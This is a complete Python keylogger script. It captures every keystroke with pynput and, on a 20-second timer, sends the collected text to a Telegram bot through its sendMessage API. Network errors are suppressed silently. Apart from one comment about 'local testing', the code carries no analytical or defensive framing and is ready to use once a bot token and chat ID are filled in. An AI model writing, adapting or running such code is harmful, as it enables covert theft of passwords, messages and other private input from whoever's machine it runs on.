import pynput.keyboard
import threading
import requests

# Global variable to store captured keystrokes
log = ""

# --- CONFIGURATION ---
# Replace these values with your actual Telegram Bot Token and Chat ID for local testing.
# IMPORTANT: Do not share your real Token/ID on public repositories!
TOKEN = "YOUR_BOT_TOKEN_HERE" 
CHAT_ID = "YOUR_CHAT_ID_HERE"
# ---------------------

def send_to_telegram(message):
    """Sends the captured log to a designated Telegram bot."""
    try:
        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage?chat_id={CHAT_ID}&text={message}"
        requests.get(url)
    except Exception:
        # Silently fail if there is no internet connection or API error
        pass

def process_key_press(key):
    """Callback function to handle individual key presses."""
    global log
    try:
        current_key = str(key.char)
    except AttributeError:
        if key == key.space:
            current_key = " "
        else:
            current_key = " [" + str(key) + "] "
    log = log + current_key

def report():
    """Timer-based function to send logs every 20 seconds."""
    global log
    if log:
        # Formatting the captured text before sending
        send_to_telegram(f"[+] Captured Input:\n{log}")
        log = "" 
    
    # Schedule the next report
    timer = threading.Timer(20, report)
    timer.start()

# Initialize the keyboard listener
keyboard_listener = pynput.keyboard.Listener(on_press=process_key_press)

# Start the monitoring process
with keyboard_listener:
    report()
    keyboard_listener.join()
